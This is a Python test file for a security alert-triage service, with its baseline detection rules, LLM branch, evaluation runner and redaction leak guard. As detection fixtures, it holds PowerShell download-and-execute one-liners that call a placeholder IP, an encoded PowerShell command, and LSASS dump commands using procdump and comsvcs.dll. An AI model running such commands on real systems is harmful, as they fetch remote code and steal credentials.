"""Week 8 day 3: baseline field conditions (BASELINE_PROFILE=week8) and the A/B/B- runner.

The runner tests build a throwaway repo tree (label files, alert set) and replace Splunk
and the provider with offline fakes. All names are fictitious.
"""

import contextlib
import csv
import io
import json
import os
from pathlib import Path
import sys
import tempfile
import unittest
from unittest.mock import patch

import httpx2

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "ai-service"))
sys.path.insert(0, str(ROOT / "evaluation"))
try:
    import check_labels as cl
    import redaction
    import run_triage_eval as runner
    from baseline_triage import baseline_triage
    from schemas import TriageInput
finally:
    sys.path.pop(0)
    sys.path.pop(0)

ENCODED = "powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ASABvAHMAdAAgAGgAaQA="


def alert(rule, **context):
    base = {"EventCode": "1", "CommandLine": "x", "TargetImage": "C:\\Windows\\system32\\lsass.exe",
            "GrantedAccess": "0x1410", "src_ip": "192.0.2.1", "failed_events": "5", "activity_type": "task"}
    return TriageInput(rule_id=rule, event_key="v1:k", context={**base, **context})


class BaselineWeek8Tests(unittest.TestCase):
    def verdict(self, item, profile="week8"):
        with patch.dict(os.environ, {"BASELINE_PROFILE": profile}):
            return baseline_triage(item)

    def test_default_profile_keeps_week6_behaviour(self):
        with patch.dict(os.environ, {"BASELINE_PROFILE": ""}):
            self.assertEqual(baseline_triage(alert("PS-001", CommandLine=ENCODED)).verdict, "needs_context")

    def test_ps001_encoded_or_download_and_execute(self):
        cases = {
            ENCODED: "true_positive",
            "powershell [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('SGk='))": "true_positive",
            "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')": "true_positive",
            "iex (iwr http://192.0.2.1/a)": "true_positive",
            "(New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')": "needs_context",  # no execute
            "Get-Process | Sort-Object CPU": "needs_context",
        }
        for command, expected in cases.items():
            with self.subTest(command=command):
                report = self.verdict(alert("PS-001", CommandLine=command))
                self.assertEqual(report.verdict, expected)
                self.assertTrue(report.evidence)

    def test_cd001_dump_command_concludes_on_its_command_line(self):
        # Sysmon 1 dump alerts carry no TargetImage/GrantedAccess; since day 3 they only
        # need EventCode and CommandLine (schemas.REQUIRED_CONTEXT_BY_EVENT).
        dump = alert("CD-001", EventCode="1", TargetImage="N/A", GrantedAccess="N/A",
                     CommandLine="procdump.exe -accepteula -ma lsass.exe out.dmp")
        self.assertEqual(self.verdict(dump).verdict, "true_positive")
        self.assertEqual(self.verdict(alert("CD-001", EventCode="1", CommandLine="N/A")).verdict, "needs_context")
        self.assertEqual(self.verdict(alert("CD-001", EventCode="10", GrantedAccess="0x1fffff")).verdict,
                         "needs_context")

    def test_bf001_threshold_and_persist_stays_open(self):
        self.assertEqual(self.verdict(alert("BF-001", EventCode="4625", failed_events="10")).verdict, "true_positive")
        self.assertEqual(self.verdict(alert("BF-001", EventCode="4625", failed_events="9")).verdict, "needs_context")
        self.assertEqual(self.verdict(alert("BF-001", EventCode="4625", failed_events="many")).verdict, "needs_context")
        self.assertEqual(self.verdict(alert("PERSIST-REVIEW", EventCode="4698")).verdict, "needs_context")

    def test_missing_required_context_always_wins(self):
        self.assertEqual(self.verdict(alert("PS-001", CommandLine="N/A")).verdict, "needs_context")


class RequiredContextByEventTests(unittest.TestCase):
    """The CD-001 Sysmon 1 override applies to every branch, the LLM gate included."""

    def test_override_only_for_cd001_sysmon1(self):
        from schemas import REQUIRED_CONTEXT, required_context
        self.assertEqual(required_context("CD-001", "1"), ("EventCode", "CommandLine"))
        self.assertEqual(required_context("CD-001", 1), ("EventCode", "CommandLine"))
        self.assertEqual(required_context("CD-001", "10"), REQUIRED_CONTEXT["CD-001"])
        self.assertEqual(required_context("CD-001", None), REQUIRED_CONTEXT["CD-001"])
        self.assertEqual(required_context("PS-001", "1"), REQUIRED_CONTEXT["PS-001"])
        self.assertEqual(required_context("LM-001", "1"), ())

    def test_missing_context_follows_the_event_code(self):
        dump = TriageInput(rule_id="CD-001", event_key="v1:k",
                           context={"EventCode": "1", "CommandLine": "rundll32 comsvcs.dll MiniDump 672 x full",
                                    "TargetImage": None, "GrantedAccess": None})
        self.assertEqual(dump.missing_context(), ())
        access = TriageInput(rule_id="CD-001", event_key="v1:k",
                             context={"EventCode": "10", "CommandLine": "x", "TargetImage": None, "GrantedAccess": None})
        self.assertEqual(access.missing_context(), ("TargetImage", "GrantedAccess"))

    def test_llm_may_conclude_on_a_cd001_dump_command(self):
        from fastapi.testclient import TestClient
        from llm_client import DEEPSEEK_URL
        from main import app
        content = {"severity": "high", "verdict": "true_positive", "summary": "LSASS dump command.",
                   "evidence": [{"field": "EventCode", "value": "1"}], "next_steps": ["Isolate the host."]}
        reply = httpx2.Response(200, json={"choices": [{"finish_reason": "stop", "message": {
            "content": json.dumps(content)}}]}, request=httpx2.Request("POST", DEEPSEEK_URL))
        payload = {"result": {"rule_id": "CD-001", "event_key": "v1:" + "c" * 64, "_time": "1800000000",
                              "host": "WKS-1", "EventCode": "1", "TargetImage": "N/A", "GrantedAccess": "N/A",
                              "CommandLine": "procdump.exe -accepteula -ma lsass.exe out.dmp"}}
        env = {"LLM_PROVIDER": "deepseek", "LLM_MODEL": "deepseek-flash", "DEEPSEEK_API_KEY": "sk-unit-test",
               "LLM_API_KEY": "", "ENRICHMENT_ENABLED": "false", "LLM_REDACT_NAMES_FILE": "",
               "LLM_REDACT_MAP_FILE": "", "LLM_TEMPERATURE": "", "LLM_REASONING_EFFORT": ""}
        with patch.dict(os.environ, env), patch("llm_client.httpx2.post", return_value=reply), \
                patch.object(redaction, "DEFAULT_NAMES_FILE", ROOT / ".local" / "no-such-names.json"), \
                TestClient(app) as client:
            response = client.post("/triage", params={"mode": "llm"}, json=payload)
            self.assertEqual(response.status_code, 200, response.text)
            self.assertEqual(response.json()["verdict"], "true_positive")
            payload["result"]["EventCode"] = "10"  # same answer on a Sysmon 10 alert without access fields
            self.assertEqual(client.post("/triage", params={"mode": "llm"}, json=payload).status_code, 502)


class ConnectRetryTests(unittest.TestCase):
    """llm_client retries once when the connection cannot be opened (request never sent)."""

    PAYLOAD = {"result": {"rule_id": "PS-001", "event_key": "v1:" + "d" * 64, "_time": "1800000000",
                          "host": "WKS-1", "EventCode": "1", "CommandLine": "powershell.exe -c Get-Date"}}

    def setUp(self):
        from fastapi.testclient import TestClient
        from main import app
        self.enterContext(patch.dict(os.environ, {
            "LLM_PROVIDER": "deepseek", "LLM_MODEL": "deepseek-flash", "DEEPSEEK_API_KEY": "sk-unit-test",
            "LLM_API_KEY": "", "ENRICHMENT_ENABLED": "false", "LLM_REDACT_NAMES_FILE": "", "LLM_REDACT_MAP_FILE": "",
            "LLM_TEMPERATURE": "", "LLM_REASONING_EFFORT": "", "TRIAGE_DEADLINE_SECONDS": "40"}))
        self.enterContext(patch.object(redaction, "DEFAULT_NAMES_FILE", ROOT / ".local" / "no-such-names.json"))
        self.client = self.enterContext(TestClient(app))

    def ok(self, url, **kwargs):
        content = {"severity": "low", "verdict": "needs_context", "summary": "s",
                   "evidence": [{"field": "EventCode", "value": "1"}], "next_steps": ["n"]}
        return httpx2.Response(200, json={"choices": [{"finish_reason": "stop", "message": {
            "content": json.dumps(content)}}]}, request=httpx2.Request("POST", url))

    def post_with(self, effects):
        queue = list(effects)

        def transport_call(url, **kwargs):
            effect = queue.pop(0)
            if isinstance(effect, BaseException):
                raise effect
            return effect(url, **kwargs)

        with patch("llm_client.httpx2.post", side_effect=transport_call) as transport:
            response = self.client.post("/triage", params={"mode": "llm"}, json=self.PAYLOAD)
        return response, transport

    def test_connect_timeout_then_success(self):
        response, transport = self.post_with([httpx2.ConnectTimeout("syn"), self.ok])
        self.assertEqual(response.status_code, 200)
        self.assertEqual(transport.call_count, 2)
        first, second = (c.kwargs["timeout"] for c in transport.call_args_list)
        self.assertLessEqual(second, first)  # the retry only gets what is left of the budget

    def test_only_one_retry(self):
        response, transport = self.post_with([httpx2.ConnectError("refused")] * 3)
        self.assertEqual((response.status_code, response.json()["error"]["code"]), (503, "LLM_UNAVAILABLE"))
        self.assertEqual(transport.call_count, 2)
        response, transport = self.post_with([httpx2.ConnectTimeout("syn")] * 3)
        self.assertEqual((response.status_code, response.json()["error"]["code"]), (504, "LLM_TIMEOUT"))
        self.assertEqual(transport.call_count, 2)

    def test_read_timeouts_and_http_errors_are_not_retried(self):
        response, transport = self.post_with([httpx2.ReadTimeout("slow"), self.ok])
        self.assertEqual((response.status_code, transport.call_count), (504, 1))
        busy = lambda url, **kw: httpx2.Response(503, request=httpx2.Request("POST", url))
        response, transport = self.post_with([busy, self.ok])
        self.assertEqual((response.status_code, transport.call_count), (503, 1))

    def test_no_retry_when_too_little_time_is_left(self):
        with patch.dict(os.environ, {"TRIAGE_DEADLINE_SECONDS": "6"}):  # budget ~3 s < MIN_RETRY_SECONDS
            response, transport = self.post_with([httpx2.ConnectTimeout("syn"), self.ok])
        self.assertEqual((response.status_code, transport.call_count), (504, 1))


HOST, USER = "WKS-HANOI-07", "tran.binh"
PAYLOADS = [
    {"_time": "1800000000", "host": HOST, "User": f"ACME\\{USER}", "EventCode": "1", "rule_id": "PS-001",
     "CommandLine": ENCODED + f" -File C:\\Users\\{USER}\\a.ps1", "Image": "powershell.exe",
     "ProcessGuid": "{11111111-2222-3333-4444-555555555555}", "event_key": "v1:" + "a" * 64},
    {"_time": "1800000100", "host": HOST, "User": "NT AUTHORITY\\SYSTEM", "EventCode": "4698",
     "rule_id": "PERSIST-REVIEW", "CommandLine": "TaskCreated: \\T", "TaskName": "\\T", "activity_type": "task",
     "event_key": "v1:" + "b" * 64},
]


def write_tree(tmp: Path) -> None:
    (tmp / "evaluation").mkdir()
    (tmp / ".local" / "eval").mkdir(parents=True)
    run = {"run_id": "t-1", "split": "tuning", "source": "historical-lab", "run_kind": "attack",
           "scenario": "powershell", "variant": "all", "case_type": "variant", "start_utc": "2027-01-15T08:00:00Z",
           "end_utc": "2027-01-15T08:02:00Z", "run_basis": "fixture", "assigned_at_utc": "2027-01-15T07:00:00Z",
           "notes": ""}
    with (tmp / "evaluation" / "splits.csv").open("w", encoding="utf-8", newline="") as handle:
        writer = csv.DictWriter(handle, fieldnames=cl.SPLITS_COLUMNS)
        writer.writeheader()
        writer.writerow(run)
    with (tmp / "evaluation" / "ground_truth.csv").open("w", encoding="utf-8", newline="") as handle:
        writer = csv.DictWriter(handle, fieldnames=cl.GROUND_TRUTH_COLUMNS)
        writer.writeheader()
        for n, payload in enumerate(PAYLOADS, start=1):
            writer.writerow({"sample_id": f"t-{n:04d}", "event_key": payload["event_key"], "run_id": "t-1",
                             "activity_id": f"a-{n}", "rule_id": payload["rule_id"],
                             "alert_time_utc": f"2027-01-15T08:0{n - 1}:40Z", "label": "attack",
                             "label_basis": "fixture", "severity_label": "medium", "technique_label": "T1059.001",
                             "severity_technique_basis": "scenario-table-v1",
                             "labeled_at_utc": "2027-01-15T09:00:00Z", "notes": ""})
    lines = [json.dumps({"_meta": {"name": "tuning"}})] + [json.dumps({"result": p}) for p in PAYLOADS]
    (tmp / ".local" / "eval" / "alerts-tuning.jsonl").write_text("\n".join(lines) + "\n", encoding="utf-8")


class RunnerTest(unittest.TestCase):
    env = {"LLM_PROVIDER": "mock"}

    def setUp(self):
        self.tmp = Path(self.enterContext(tempfile.TemporaryDirectory()))
        write_tree(self.tmp)
        self.enterContext(patch.object(runner, "ROOT", self.tmp))
        self.enterContext(patch.object(redaction, "DEFAULT_NAMES_FILE", self.tmp / ".local" / "redact-names.json"))
        self.enterContext(patch.dict(os.environ, {
            **self.env, "ENRICHMENT_ENABLED": "false", "SPLUNK_REST_URL": "https://splunk.test:8089",
            "SPLUNK_TRIAGE_USERNAME": "reader", "SPLUNK_TRIAGE_PASSWORD": "secret", "SPLUNK_CA_FILE": "",
            "LLM_REDACT_NAMES_FILE": "", "LLM_REDACT_MAP_FILE": "", "BASELINE_PROFILE": ""}))
        real_client = httpx2.Client
        self.enterContext(patch("splunk_context.httpx2.Client", side_effect=lambda **_: real_client(
            transport=httpx2.MockTransport(lambda request: httpx2.Response(200, json={"results": []})))))

    def run_main(self, *args):
        with contextlib.redirect_stdout(io.StringIO()):
            return runner.main(["--split", "tuning", "--warmup", "0", *args])

    def calls(self, name):
        return list(csv.DictReader((self.tmp / "evaluation" / "results" / name / "calls.csv").open(encoding="utf-8")))


class RunnerMockTests(RunnerTest):
    def test_three_branches_on_the_same_alerts_with_config_and_no_free_text(self):
        self.assertEqual(self.run_main("--name", "r1", "--mock"), 0)
        rows = self.calls("r1")
        self.assertEqual(len(rows), 6)
        self.assertEqual({(r["sample_id"], r["branch"]) for r in rows},
                         {(s, b) for s in ("t-0001", "t-0002") for b in ("A", "B-", "B")})
        self.assertEqual(tuple(rows[0]), runner.CALL_COLUMNS)
        self.assertNotIn("summary", runner.CALL_COLUMNS)
        encoded_a = next(r for r in rows if r["sample_id"] == "t-0001" and r["branch"] == "A")
        self.assertEqual(encoded_a["verdict"], "true_positive")  # week8 baseline profile
        self.assertEqual(next(r for r in rows if r["sample_id"] == "t-0001" and r["branch"] == "B")["enrichment_status"],
                         "empty")
        config = json.loads((self.tmp / "evaluation" / "results" / "r1" / "config.json").read_text(encoding="utf-8"))
        import llm_client
        self.assertEqual(config["prompt_version"], llm_client.PROMPT_VERSION)
        self.assertEqual(config["settings"]["BASELINE_PROFILE"], "week8")
        self.assertEqual(len(config["files_sha256"]), len(runner.HASHED_FILES))
        reports = (self.tmp / ".local" / "eval" / "results" / "r1" / "reports.jsonl").read_text(encoding="utf-8")
        self.assertEqual(len(reports.splitlines()), 6)

    def test_existing_result_folder_is_never_overwritten(self):
        self.run_main("--name", "r1", "--mock")
        with self.assertRaises(SystemExit):
            self.run_main("--name", "r1", "--mock")

    def test_leak_guard_blocks_unredacted_messages_in_a_dry_run(self):
        identity = lambda a, e, k=None: redaction.Redaction(a, e, redaction.Redactor({}))
        with patch("llm_client.redact", side_effect=identity):
            self.assertEqual(self.run_main("--name", "leak", "--mock"), 1)
        rows = self.calls("leak")
        self.assertEqual({r["error_code"] for r in rows if r["branch"] != "A"}, {"LEAK_BLOCKED"})
        self.assertTrue(all(r["http_status"] == "200" for r in rows if r["branch"] == "A"))


class RunnerRealProviderTests(RunnerTest):
    env = {"LLM_PROVIDER": "deepseek", "LLM_MODEL": "deepseek-flash", "DEEPSEEK_API_KEY": "sk-unit-test",
           "LLM_API_KEY": "", "LLM_TEMPERATURE": "", "LLM_REASONING_EFFORT": ""}

    def setUp(self):
        super().setUp()
        (self.tmp / ".local" / "redact-names.json").write_text(json.dumps({"hosts": [HOST]}), encoding="utf-8")
        self.sent = []

        def fake_post(url, **kwargs):
            self.sent.append(kwargs["json"])
            content = {"severity": "medium", "verdict": "needs_context", "summary": "s",
                       "evidence": [{"field": "EventCode", "value": json.loads(kwargs["json"]["messages"][1]["content"])
                                     ["context"]["EventCode"]}], "next_steps": ["n"]}
            return httpx2.Response(200, json={"model": "deepseek-v4-flash", "usage": {
                "prompt_tokens": 900, "completion_tokens": 120, "prompt_cache_hit_tokens": 640},
                "choices": [{"finish_reason": "stop", "message": {"content": json.dumps(content)}}]},
                request=httpx2.Request("POST", url))
        self.enterContext(patch("llm_client.httpx2.post", side_effect=fake_post))

    def test_served_model_and_tokens_are_recorded(self):
        self.assertEqual(self.run_main("--name", "ds", "--branches", "B-"), 0)
        rows = self.calls("ds")
        self.assertEqual(len(self.sent), 2)
        self.assertEqual({(r["served_model"], r["prompt_tokens"], r["completion_tokens"], r["cached_tokens"])
                          for r in rows}, {("deepseek-v4-flash", "900", "120", "640")})
        self.assertNotIn(HOST.casefold(), json.dumps(self.sent).casefold())
        # The local reports file keeps the redacted request for offline classification.
        reports = [json.loads(line) for line in (self.tmp / ".local" / "eval" / "results" / "ds" / "reports.jsonl")
                   .read_text(encoding="utf-8").splitlines()]
        stored = json.loads(reports[0]["provider"][-1]["sent"])
        self.assertEqual(stored["context"]["host"], "HOST-1")

    def test_leak_guard_stops_the_request_before_it_is_sent(self):
        identity = lambda a, e, k=None: redaction.Redaction(a, e, redaction.Redactor({}))
        with patch("llm_client.redact", side_effect=identity):
            self.assertEqual(self.run_main("--name", "leak", "--branches", "B-"), 1)
        self.assertEqual(self.sent, [])
        self.assertEqual({r["error_code"] for r in self.calls("leak")}, {"LEAK_BLOCKED"})

    def test_connect_timeout_is_recorded_with_its_type(self):
        def refuse(url, **kwargs):
            raise httpx2.ConnectTimeout("no route")
        with patch("llm_client.httpx2.post", side_effect=refuse):
            self.assertEqual(self.run_main("--name", "timeout", "--branches", "B-"), 0)
        rows = self.calls("timeout")
        self.assertEqual({(r["http_status"], r["error_code"], r["provider_error"], r["first_error"],
                           r["provider_calls"], r["enrichment_status"]) for r in rows},
                         {("504", "LLM_TIMEOUT", "ConnectTimeout", "ConnectTimeout", "2", "")})
        self.assertTrue(all(r["provider_ms"] != "" for r in rows))

    def test_real_provider_needs_the_names_file(self):
        (self.tmp / ".local" / "redact-names.json").unlink()
        with self.assertRaises(SystemExit):
            self.run_main("--name", "nofile")


class LeakTermTests(unittest.TestCase):
    def test_a_name_joined_with_hyphen_or_underscore_is_a_leak(self):
        terms = runner.leak_terms({"result": {"host": HOST}}, {"domains": ["ACME"]})
        for text in (f"RUN-{HOST}-1", f"dump_{HOST}.zip", "Task-ACME"):
            self.assertIsNotNone(terms.search(text), text)
        self.assertIsNone(terms.search(f"ACMETool {HOST}9"))

    def test_builtin_principals_and_group_names_are_not_leaks(self):
        pattern = runner.leak_terms({"result": {"host": "H1-PC", "User": "NT AUTHORITY\\SYSTEM"}},
                                    {"users": ["Administrator"]})
        self.assertIsNone(pattern.search('{"User": "NT AUTHORITY\\\\SYSTEM", "IntegrityLevel": "System"}'))
        self.assertIsNone(pattern.search("net localgroup Administrators USER-1 /add"))
        self.assertIsNotNone(pattern.search("runas /user:Administrator cmd"))
        self.assertIsNotNone(pattern.search("ping h1-pc"))

    def test_sid_of_a_4104_alert_is_a_leak_term(self):
        sid = "S-1-5-21-1-2-3-500"
        self.assertIsNotNone(runner.leak_terms({"result": {"User": f"SID:{sid}"}}, {}).search(f"owner {sid}"))


if __name__ == "__main__":
    unittest.main()
